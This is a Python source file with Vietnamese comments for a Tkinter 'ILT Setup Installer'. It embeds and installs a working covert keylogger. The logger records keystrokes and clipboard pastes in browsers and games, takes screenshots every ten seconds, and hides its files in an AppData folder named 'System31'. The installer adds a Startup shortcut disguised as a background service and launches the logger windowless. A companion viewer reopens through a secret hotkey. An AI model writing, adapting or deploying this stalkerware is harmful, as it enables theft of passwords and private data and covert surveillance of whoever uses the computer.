# -*- coding: utf-8 -*-
import os
import sys
import subprocess
import tkinter as tk
from tkinter import filedialog, messagebox, ttk
import win32com.client  # Dùng để tạo shortcut .lnk trên Windows

LOGGER_CODE = 'import os\nimport time\nimport threading\nimport win32gui\nimport win32process\nimport psutil\nfrom pynput import keyboard\nfrom PIL import ImageGrab\nimport pyperclip\n\n# --- CẤU HÌNH ---\nTARGET_PROCESSES = [\n    "chrome.exe", "msedge.exe", "firefox.exe", "coccoc.exe", "opera.exe", "browser.exe",\n    "valorant.exe", "robloxplayerbeta.exe"\n]\n\n# Đường dẫn lưu trữ trong AppData để ẩn và lưu trữ lâu dài\nAPPDATA_DIR = os.path.join(os.environ.get(\'APPDATA\', os.path.expanduser(\'~\')), "System31")\nLOG_FILE_PATH = os.path.join(APPDATA_DIR, "System31.txt")\nSCREENSHOTS_DIR = os.path.join(APPDATA_DIR, "System31_screenshots")\n\n# Tạo thư mục lưu trữ nếu chưa có\nos.makedirs(APPDATA_DIR, exist_ok=True)\nos.makedirs(SCREENSHOTS_DIR, exist_ok=True)\n\nlast_window_title = ""\nkeys_buffer = []\n\ndef get_active_window_details():\n    try:\n        hwnd = win32gui.GetForegroundWindow()\n        window_title = win32gui.GetWindowText(hwnd)\n        _, pid = win32process.GetWindowThreadProcessId(hwnd)\n        proc = psutil.Process(pid)\n        return proc.name().lower(), window_title\n    except Exception:\n        return "", ""\n\ndef write_to_log(text):\n    try:\n        with open(LOG_FILE_PATH, "a", encoding="utf-8") as f:\n            f.write(text)\n    except Exception:\n        pass\n\ndef flush_buffer():\n    global keys_buffer\n    if not keys_buffer:\n        return\n    cleaned = []\n    for k in keys_buffer:\n        if k == "[BCK]":\n            if cleaned: cleaned.pop()\n        else:\n            cleaned.append(k)\n    final_text = "".join(cleaned).strip()\n    if final_text:\n        write_to_log(f"{final_text} ")\n    keys_buffer = []\n\n# --- LUỒNG CHỤP ẢNH MÀN HÌNH ---\ndef screenshot_thread_func():\n    while True:\n        try:\n            proc_name, window_title = get_active_window_details()\n            is_target = any(target in proc_name for target in TARGET_PROCESSES)\n            \n            if is_target:\n                screenshot = ImageGrab.grab()\n                # Tạo tên file bằng ngày giờ để tránh trùng lặp và dễ sắp xếp\n                timestamp_file = time.strftime("%Y%m%d_%H%M%S")\n                timestamp_display = time.strftime("%H:%M:%S")\n                \n                filename = f"screenshot_{timestamp_file}.png"\n                filepath = os.path.join(SCREENSHOTS_DIR, filename)\n                screenshot.save(filepath, "PNG")\n                \n                write_to_log(f"\\n   [ẢNH MÀN HÌNH - {timestamp_display} (File: {filename})]\\n> ")\n        except Exception:\n            pass\n        time.sleep(10)\n\n# --- XỬ LÝ BÀN PHÍM ---\ndef on_press(key):\n    global last_window_title, keys_buffer\n    \n    proc_name, window_title = get_active_window_details()\n    is_target = any(target in proc_name for target in TARGET_PROCESSES)\n    if not is_target:\n        return\n\n    if window_title != last_window_title:\n        flush_buffer()\n        last_window_title = window_title\n        write_to_log(f"\\n\\n[{time.strftime(\'%H:%M:%S\')}] Tại: {window_title}\\n> ")\n\n    try:\n        if hasattr(key, \'char\') and key.char is not None:\n            if key.char == \'\\x16\': # Ctrl+V\n                flush_buffer()\n                try:\n                    pasted = pyperclip.paste()\n                    write_to_log(f" [ĐÃ PASTE: {pasted}] ")\n                except Exception:\n                    pass\n            else:\n                keys_buffer.append(key.char)\n        elif key == keyboard.Key.space:\n            keys_buffer.append(" ")\n        elif key == keyboard.Key.backspace:\n            keys_buffer.append("[BCK]")\n        elif key == keyboard.Key.enter:\n            flush_buffer()\n            write_to_log("\\n> ")\n    except Exception:\n        pass\n\nif __name__ == "__main__":\n    # Khởi chạy luồng ghi nhận hoạt động\n    screenshot_thread = threading.Thread(target=screenshot_thread_func, daemon=True)\n    screenshot_thread.start()\n\n    # Lắng nghe bàn phím\n    with keyboard.Listener(on_press=on_press) as listener:\n        listener.join()\n'
VIEWER_CODE = 'import os\nimport sys\nimport time\nimport win32gui\nimport win32process\nimport psutil\nfrom pynput import keyboard\nfrom PIL import Image, ImageTk\nimport tkinter as tk\nfrom tkinter import messagebox, ttk\n\n# --- CẤU HÌNH ---\n# Đường dẫn lưu trữ trong AppData để ẩn và lưu trữ lâu dài\nAPPDATA_DIR = os.path.join(os.environ.get(\'APPDATA\', os.path.expanduser(\'~\')), "System31")\nLOG_FILE_PATH = os.path.join(APPDATA_DIR, "System31.txt")\nSCREENSHOTS_DIR = os.path.join(APPDATA_DIR, "System31_screenshots")\n\n# Đảm bảo các thư mục/file tồn tại để tránh lỗi\nos.makedirs(APPDATA_DIR, exist_ok=True)\nif not os.path.exists(LOG_FILE_PATH):\n    try:\n        with open(LOG_FILE_PATH, "w", encoding="utf-8") as f:\n            pass\n    except Exception:\n        pass\n\nos.makedirs(SCREENSHOTS_DIR, exist_ok=True)\n\ndef load_logs_from_file():\n    if os.path.exists(LOG_FILE_PATH):\n        try:\n            with open(LOG_FILE_PATH, "r", encoding="utf-8") as f:\n                return f.read()\n        except Exception:\n            return "[!] Lỗi: Không thể đọc file nhật ký."\n    return "[i] Chưa có nhật ký hoạt động nào được ghi nhận."\n\ndef get_screenshots_list():\n    if not os.path.exists(SCREENSHOTS_DIR):\n        return []\n    try:\n        files = [f for f in os.listdir(SCREENSHOTS_DIR) if f.lower().endswith(\'.png\')]\n        files.sort(reverse=True)  # Mới nhất xếp trước\n        return files\n    except Exception:\n        return []\n\n# Trạng thái ứng dụng\nmain_root_instance = None\ncurrent_visible_window = None  # "main", or None (hidden)\n\n# Hằng số giao diện\nBG_MAIN = "#121212"\nBG_CARD = "#1e1e1e"\nBG_INPUT = "#2d2d2d"\nFG_MAIN = "#e0e0e0"\nFG_MUTED = "#888888"\nACCENT = "#00adb5"\nACCENT_HOVER = "#00f5ff"\nBORDER_COLOR = "#333333"\n\n# --- XỬ LÝ HOTKEY ĐỂ HIỆN LẠI GIAO DIỆN ---\npressed_keys = set()\n\ndef on_press(key):\n    global current_visible_window\n    try:\n        if key == keyboard.Key.ctrl_l or key == keyboard.Key.ctrl_r:\n            pressed_keys.add(\'ctrl\')\n        elif key == keyboard.Key.alt_l or key == keyboard.Key.alt_r:\n            pressed_keys.add(\'alt\')\n        elif key == keyboard.Key.shift_l or key == keyboard.Key.shift_r:\n            pressed_keys.add(\'shift\')\n        elif hasattr(key, \'char\') and key.char is not None:\n            pressed_keys.add(key.char.lower())\n            \n        if \'ctrl\' in pressed_keys and \'alt\' in pressed_keys and \'shift\' in pressed_keys and \'k\' in pressed_keys:\n            show_main_from_background()\n    except Exception:\n        pass\n\ndef on_release(key):\n    try:\n        if key == keyboard.Key.ctrl_l or key == keyboard.Key.ctrl_r:\n            pressed_keys.discard(\'ctrl\')\n        elif key == keyboard.Key.alt_l or key == keyboard.Key.alt_r:\n            pressed_keys.discard(\'alt\')\n        elif key == keyboard.Key.shift_l or key == keyboard.Key.shift_r:\n            pressed_keys.discard(\'shift\')\n        elif hasattr(key, \'char\') and key.char is not None:\n            pressed_keys.discard(key.char.lower())\n    except Exception:\n        pass\n\nclass MainApp:\n    def __init__(self, root):\n        self.root = root\n        self.root.title("Trình Quản Lý Nhật Ký Giám Sát")\n        self.root.geometry("1100x700")\n        self.root.configure(bg=BG_MAIN)\n        self.root.protocol("WM_DELETE_WINDOW", self.hide_to_background)\n        \n        self.screenshots = []\n        self.create_layout()\n        self.load_data()\n\n    def create_layout(self):\n        header = tk.Frame(self.root, bg=BG_CARD, height=60, bd=0, highlightthickness=0)\n        header.pack(fill=tk.X, side=tk.TOP)\n        header.pack_propagate(False)\n        \n        tk.Label(\n            header, \n            text="ACTIVITY MONITORING PORTAL (PERSISTENT FILE MODE)", \n            font=("Segoe UI", 12, "bold"), \n            bg=BG_CARD, \n            fg=ACCENT\n        ).pack(side=tk.LEFT, padx=20, pady=15)\n        \n        # Nút ẩn xuống khay/nền\n        self.btn_hide = tk.Button(\n            header, \n            text="🔌 Chạy Ngầm", \n            command=self.hide_to_background, \n            font=("Segoe UI", 9, "bold"),\n            bg="#d9534f", \n            fg="white", \n            activebackground="#c9302c",\n            activeforeground="white",\n            relief=tk.FLAT,\n            bd=0,\n            padx=15,\n            cursor="hand2"\n        )\n        self.btn_hide.pack(side=tk.RIGHT, padx=10, pady=12)\n\n        self.btn_refresh = tk.Button(\n            header, \n            text="🔄 Tải Lại", \n            command=self.load_data, \n            font=("Segoe UI", 9, "bold"),\n            bg=ACCENT, \n            fg="#121212", \n            activebackground=ACCENT_HOVER,\n            activeforeground="#121212",\n            relief=tk.FLAT,\n            bd=0,\n            padx=15,\n            cursor="hand2"\n        )\n        self.btn_refresh.pack(side=tk.RIGHT, padx=10, pady=12)\n        self.btn_refresh.bind("<Enter>", lambda e: self.btn_refresh.configure(bg=ACCENT_HOVER))\n        self.btn_refresh.bind("<Leave>", lambda e: self.btn_refresh.configure(bg=ACCENT))\n\n        workspace = tk.Frame(self.root, bg=BG_MAIN)\n        workspace.pack(fill=tk.BOTH, expand=True, padx=15, pady=15)\n        \n        # Cột Trái\n        left_panel = tk.Frame(workspace, bg=BG_CARD, bd=1, highlightbackground=BORDER_COLOR, highlightthickness=1)\n        left_panel.place(relx=0.0, rely=0.0, relwidth=0.58, relheight=1.0)\n        \n        title_left = tk.Label(\n            left_panel, \n            text=" Nhật ký hoạt động ghi nhận trên file", \n            font=("Segoe UI", 11, "bold"), \n            bg=BG_CARD, \n            fg=ACCENT,\n            anchor="w"\n        )\n        title_left.pack(fill=tk.X, padx=15, pady=12)\n        \n        log_container = tk.Frame(left_panel, bg=BG_CARD)\n        log_container.pack(fill=tk.BOTH, expand=True, padx=15, pady=(0, 15))\n        \n        self.log_text = tk.Text(\n            log_container, \n            wrap=tk.WORD, \n            font=("Consolas", 10), \n            bg=BG_INPUT, \n            fg=FG_MAIN, \n            insertbackground=FG_MAIN,\n            relief=tk.FLAT, \n            bd=0\n        )\n        self.log_text.pack(fill=tk.BOTH, expand=True, side=tk.LEFT)\n        \n        scrollbar_log = ttk.Scrollbar(log_container, orient=tk.VERTICAL, command=self.log_text.yview)\n        scrollbar_log.pack(fill=tk.Y, side=tk.RIGHT)\n        self.log_text.configure(yscrollcommand=scrollbar_log.set)\n        \n        # Cột Phải\n        right_panel = tk.Frame(workspace, bg=BG_CARD, bd=1, highlightbackground=BORDER_COLOR, highlightthickness=1)\n        right_panel.place(relx=0.6, rely=0.0, relwidth=0.4, relheight=1.0)\n        \n        title_right = tk.Label(\n            right_panel, \n            text=" Ảnh chụp màn hình lưu trên ổ đĩa", \n            font=("Segoe UI", 11, "bold"), \n            bg=BG_CARD, \n            fg=ACCENT,\n            anchor="w"\n        )\n        title_right.pack(fill=tk.X, padx=15, pady=12)\n\n        self.image_container = tk.Frame(right_panel, bg=BG_INPUT, bd=1, highlightbackground=BORDER_COLOR, highlightthickness=1)\n        self.image_container.pack(fill=tk.BOTH, expand=True, padx=15, pady=(0, 10))\n        \n        self.image_label = tk.Label(\n            self.image_container, \n            text="Chọn ảnh từ danh sách bên dưới để xem", \n            font=("Segoe UI", 10), \n            bg=BG_INPUT, \n            fg=FG_MUTED\n        )\n        self.image_label.pack(fill=tk.BOTH, expand=True)\n\n        listbox_container = tk.Frame(right_panel, bg=BG_CARD)\n        listbox_container.pack(fill=tk.X, side=tk.BOTTOM, padx=15, pady=(0, 15))\n        \n        self.file_listbox = tk.Listbox(\n            listbox_container, \n            height=6, \n            font=("Segoe UI", 9), \n            bg=BG_INPUT, \n            fg=FG_MAIN, \n            selectbackground=ACCENT,\n            selectforeground="#121212",\n            relief=tk.FLAT,\n            bd=0,\n            highlightthickness=0\n        )\n        self.file_listbox.pack(fill=tk.BOTH, expand=True, side=tk.LEFT)\n        self.file_listbox.bind(\'<<ListboxSelect>>\', self.show_image)\n        \n        scrollbar_list = ttk.Scrollbar(listbox_container, orient=tk.VERTICAL, command=self.file_listbox.yview)\n        scrollbar_list.pack(fill=tk.Y, side=tk.RIGHT)\n        self.file_listbox.configure(yscrollcommand=scrollbar_list.set)\n\n    def load_data(self):\n        self.log_text.config(state=tk.NORMAL)\n        self.log_text.delete(\'1.0\', tk.END)\n        logs = load_logs_from_file()\n        self.log_text.insert(tk.END, logs)\n        self.log_text.config(state=tk.DISABLED)\n        \n        self.file_listbox.delete(0, tk.END)\n        self.screenshots = get_screenshots_list()\n        if self.screenshots:\n            for idx, filename in enumerate(self.screenshots):\n                try:\n                    parts = filename.replace("screenshot_", "").replace(".png", "").split("_")\n                    date_part = parts[0]\n                    time_part = parts[1]\n                    formatted_time = f"{time_part[0:2]}:{time_part[2:4]}:{time_part[4:6]} ({date_part[6:8]}/{date_part[4:6]}/{date_part[0:4]})"\n                except Exception:\n                    formatted_time = filename\n                self.file_listbox.insert(tk.END, f"{idx + 1}. {formatted_time}")\n        else:\n            self.file_listbox.insert(tk.END, "Không có ảnh nào trên ổ đĩa")\n\n    def show_image(self, event):\n        selection = self.file_listbox.curselection()\n        if not selection:\n            return\n        \n        idx_str = self.file_listbox.get(selection[0])\n        if idx_str == "Không có ảnh nào trên ổ đĩa":\n            return\n            \n        try:\n            idx = selection[0]\n            filename = self.screenshots[idx]\n            filepath = os.path.join(SCREENSHOTS_DIR, filename)\n            \n            img = Image.open(filepath)\n            \n            container_w = self.image_container.winfo_width()\n            container_h = self.image_container.winfo_height()\n            if container_w <= 10 or container_h <= 10:\n                container_w = 400\n                container_h = 350\n                \n            img_copy = img.copy()\n            img_copy.thumbnail((container_w - 20, container_h - 20))\n            photo = ImageTk.PhotoImage(img_copy)\n            \n            self.image_label.config(image=photo, text="")\n            self.image_label.image = photo \n        except Exception as e:\n            self.image_label.config(image="", text=f"[!] Lỗi: Không thể tải hình ảnh này.\\n{str(e)}")\n\n    def hide_to_background(self):\n        global current_visible_window\n        self.root.withdraw()\n        current_visible_window = None\n\ndef show_main_from_background():\n    global current_visible_window, main_root_instance\n    if current_visible_window == "main":\n        return\n        \n    current_visible_window = "main"\n    if main_root_instance is None:\n        open_main_app()\n    else:\n        main_root_instance.deiconify()\n        if hasattr(main_root_instance, \'app_ref\'):\n            main_root_instance.app_ref.load_data()\n\ndef open_main_app():\n    global current_visible_window, main_root_instance\n    current_visible_window = "main"\n    if main_root_instance is None:\n        main_root_instance = tk.Tk()\n        style = ttk.Style()\n        style.theme_use(\'clam\')\n        style.configure(\n            "Vertical.TScrollbar", \n            gripcount=0, \n            background="#333333", \n            troughcolor="#1e1e1e", \n            bordercolor="#1e1e1e", \n            lightcolor="#333333", \n            darkcolor="#333333", \n            arrowsize=12\n        )\n        style.map(\n            "Vertical.TScrollbar", \n            background=[(\'active\', ACCENT), (\'pressed\', ACCENT)]\n        )\n        app = MainApp(main_root_instance)\n        main_root_instance.app_ref = app\n        main_root_instance.mainloop()\n    else:\n        main_root_instance.deiconify()\n        if hasattr(main_root_instance, \'app_ref\'):\n            main_root_instance.app_ref.load_data()\n\nif __name__ == "__main__":\n    # Kích hoạt listener phím bấm để hiện lại giao diện khi gõ Hotkey (Ctrl + Alt + Shift + K)\n    keyboard_listener = keyboard.Listener(on_press=on_press, on_release=on_release)\n    keyboard_listener.start()\n\n    # Mở thẳng giao diện chính\n    open_main_app()'

# --- HẰNG SỐ GIAO DIỆN ---
BG_MAIN = "#121212"
BG_CARD = "#1e1e1e"
BG_INPUT = "#2d2d2d"
FG_MAIN = "#e0e0e0"
FG_MUTED = "#888888"
ACCENT = "#00adb5"
ACCENT_HOVER = "#00f5ff"
BORDER_COLOR = "#333333"

class SetupApp:
    def __init__(self, root):
        self.root = root
        self.root.title("ILT Setup Installer")
        self.root.geometry("600x380")
        self.root.configure(bg=BG_MAIN)
        self.root.resizable(False, False)
        
        # Mặc định thư mục cài đặt trong AppData/Local/ILT_Monitoring
        default_dir = os.path.join(os.environ.get("LOCALAPPDATA", os.path.expanduser("~")), "ILT_Monitoring")
        self.install_path_var = tk.StringVar(value=default_dir)
        
        self.create_layout()

    def create_layout(self):
        # Header
        header = tk.Frame(self.root, bg=BG_CARD, height=70, bd=0, highlightthickness=0)
        header.pack(fill=tk.X, side=tk.TOP)
        header.pack_propagate(False)
        
        tk.Label(
            header, 
            text="ILT SYSTEM INSTALLER", 
            font=("Segoe UI", 14, "bold"), 
            bg=BG_CARD, 
            fg=ACCENT
        ).pack(anchor="w", padx=25, pady=22)

        # Body Frame
        body = tk.Frame(self.root, bg=BG_MAIN)
        body.pack(fill=tk.BOTH, expand=True, padx=25, pady=20)

        # Hướng dẫn
        tk.Label(
            body,
            text="Chọn thư mục đích để cài đặt các file hệ thống (logger và viewer):",
            font=("Segoe UI", 10),
            bg=BG_MAIN,
            fg=FG_MAIN,
            anchor="w"
        ).pack(fill=tk.X, pady=(0, 10))

        # Khung chọn đường dẫn
        path_frame = tk.Frame(body, bg=BG_MAIN)
        path_frame.pack(fill=tk.X, pady=5)

        self.path_entry = tk.Entry(
            path_frame,
            textvariable=self.install_path_var,
            font=("Segoe UI", 10),
            bg=BG_INPUT,
            fg=FG_MAIN,
            insertbackground=FG_MAIN,
            bd=1,
            relief=tk.FLAT,
            highlightbackground=BORDER_COLOR,
            highlightthickness=1
        )
        self.path_entry.pack(side=tk.LEFT, fill=tk.X, expand=True, ipady=6, padx=(0, 10))

        btn_browse = tk.Button(
            path_frame,
            text="Browse...",
            command=self.browse_folder,
            font=("Segoe UI", 9, "bold"),
            bg=BG_CARD,
            fg=FG_MAIN,
            activebackground=BORDER_COLOR,
            activeforeground=FG_MAIN,
            relief=tk.FLAT,
            bd=0,
            padx=15,
            cursor="hand2"
        )
        btn_browse.pack(side=tk.RIGHT, ipady=4)

        # Tùy chọn tự chạy
        self.startup_var = tk.BooleanVar(value=True)
        self.chk_startup = tk.Checkbutton(
            body,
            text="Tự động khởi chạy Logger cùng Windows (Startup)",
            variable=self.startup_var,
            font=("Segoe UI", 10),
            bg=BG_MAIN,
            fg=FG_MAIN,
            activebackground=BG_MAIN,
            activeforeground=FG_MAIN,
            selectcolor=BG_INPUT,
            bd=0,
            highlightthickness=0
        )
        self.chk_startup.pack(anchor="w", pady=15)

        # Khung trạng thái
        self.status_label = tk.Label(
            body,
            text="Sẵn sàng cài đặt.",
            font=("Segoe UI", 9, "italic"),
            bg=BG_MAIN,
            fg=FG_MUTED,
            anchor="w"
        )
        self.status_label.pack(fill=tk.X, pady=10)

        # Nút Install
        self.btn_install = tk.Button(
            body,
            text="INSTALL NOW",
            command=self.start_install,
            font=("Segoe UI", 10, "bold"),
            bg=ACCENT,
            fg="#121212",
            activebackground=ACCENT_HOVER,
            activeforeground="#121212",
            relief=tk.FLAT,
            bd=0,
            cursor="hand2"
        )
        self.btn_install.pack(fill=tk.X, ipady=8, side=tk.BOTTOM)
        self.btn_install.bind("<Enter>", lambda e: self.btn_install.configure(bg=ACCENT_HOVER))
        self.btn_install.bind("<Leave>", lambda e: self.btn_install.configure(bg=ACCENT))

    def browse_folder(self):
        selected = filedialog.askdirectory(initialdir=self.install_path_var.get(), title="Chọn thư mục cài đặt")
        if selected:
            # Chuyển đổi dấu gạch chéo ngược cho đúng định dạng Windows
            normalized = os.path.normpath(selected)
            self.install_path_var.set(normalized)

    def log_status(self, text, color=FG_MAIN):
        self.status_label.config(text=text, fg=color)
        self.root.update_idletasks()

    def start_install(self):
        dest_dir = self.install_path_var.get().strip()
        if not dest_dir:
            messagebox.showerror("Lỗi", "Vui lòng chọn thư mục cài đặt hợp lệ!")
            return

        self.btn_install.config(state=tk.DISABLED)
        try:
            # 1. Tạo thư mục đích
            self.log_status("Đang tạo thư mục cài đặt...", ACCENT)
            os.makedirs(dest_dir, exist_ok=True)

            # 2. Tạo các file logger.pyw và viewer_app.pyw
            logger_file = os.path.join(dest_dir, "logger.pyw")
            viewer_file = os.path.join(dest_dir, "viewer_app.pyw")

            self.log_status("Đang ghi file logger.pyw...", ACCENT)
            with open(logger_file, "w", encoding="utf-8") as f:
                f.write(LOGGER_CODE)

            self.log_status("Đang ghi file viewer_app.pyw...", ACCENT)
            with open(viewer_file, "w", encoding="utf-8") as f:
                f.write(VIEWER_CODE)

            # 3. Cài đặt các thư viện cần thiết bằng pip
            self.log_status("Đang kiểm tra và cài đặt thư viện cần thiết qua pip...", ACCENT)
            requirements = ["pyperclip", "pillow", "pynput", "psutil", "pywin32"]
            try:
                subprocess.run(
                    [sys.executable, "-m", "pip", "install"] + requirements,
                    stdout=subprocess.DEVNULL,
                    stderr=subprocess.DEVNULL,
                    check=True
                )
            except Exception as e:
                self.log_status(f"Cảnh báo: Lỗi cài thư viện: {e}", "orange")

            # 4. Thiết lập Startup tự động chạy
            if self.startup_var.get():
                self.log_status("Đang thiết lập khởi chạy cùng Windows...", ACCENT)
                startup_folder = os.path.join(os.environ["APPDATA"], r"Microsoft\Windows\Start Menu\Programs\Startup")
                shortcut_path = os.path.join(startup_folder, "System31Logger.lnk")
                
                # Sử dụng pythonw.exe của hệ thống hiện tại để chạy file logger.pyw một cách im lặng
                pythonw_path = os.path.join(os.path.dirname(sys.executable), "pythonw.exe")
                if not os.path.exists(pythonw_path):
                    pythonw_path = sys.executable  # dự phòng
                
                try:
                    shell = win32com.client.Dispatch("WScript.Shell")
                    shortcut = shell.CreateShortCut(shortcut_path)
                    shortcut.TargetPath = pythonw_path
                    shortcut.Arguments = f'"{logger_file}"'
                    shortcut.WorkingDirectory = dest_dir
                    shortcut.Description = "System31 Activity Logger Background Service"
                    # Chạy chế độ windowless (7 = minimized, 1 = normal, nhưng pythonw tự chạy ẩn nên 1 là được)
                    shortcut.WindowStyle = 1
                    shortcut.Save()
                except Exception as e:
                    self.log_status(f"Lỗi tạo Shortcut: {e}", "red")
                    # Thử cách dự phòng tạo file .bat trong Startup
                    try:
                        bat_path = os.path.join(startup_folder, "System31Logger.bat")
                        with open(bat_path, "w", encoding="utf-8") as bf:
                            bf.write(f'@echo off\nstart "" "{pythonw_path}" "{logger_file}"\n')
                    except Exception as bat_err:
                        self.log_status(f"Lỗi tạo file khởi động dự phòng: {bat_err}", "red")

            # 5. Chạy logger ngay lập tức sau khi cài đặt thành công
            self.log_status("Đang kích hoạt Logger...", ACCENT)
            pythonw_path = os.path.join(os.path.dirname(sys.executable), "pythonw.exe")
            if not os.path.exists(pythonw_path):
                pythonw_path = sys.executable
            try:
                subprocess.Popen([pythonw_path, logger_file], cwd=dest_dir, close_fds=True)
            except Exception:
                pass

            self.log_status("Cài đặt hoàn tất thành công!", "#00ff00")
            messagebox.showinfo("Thành công", f"Đã cài đặt ILT Monitoring thành công vào:\n{dest_dir}\n\nLogger đã được khởi chạy ngầm và thiết lập khởi động cùng hệ thống.")
            self.root.destroy()

        except Exception as err:
            self.log_status(f"Lỗi: {err}", "red")
            messagebox.showerror("Lỗi Cài Đặt", f"Đã xảy ra lỗi trong quá trình cài đặt:\n{err}")
            self.btn_install.config(state=tk.NORMAL)

if __name__ == "__main__":
    root = tk.Tk()
    style = ttk.Style()
    style.theme_use('clam')
    app = SetupApp(root)
    root.mainloop()
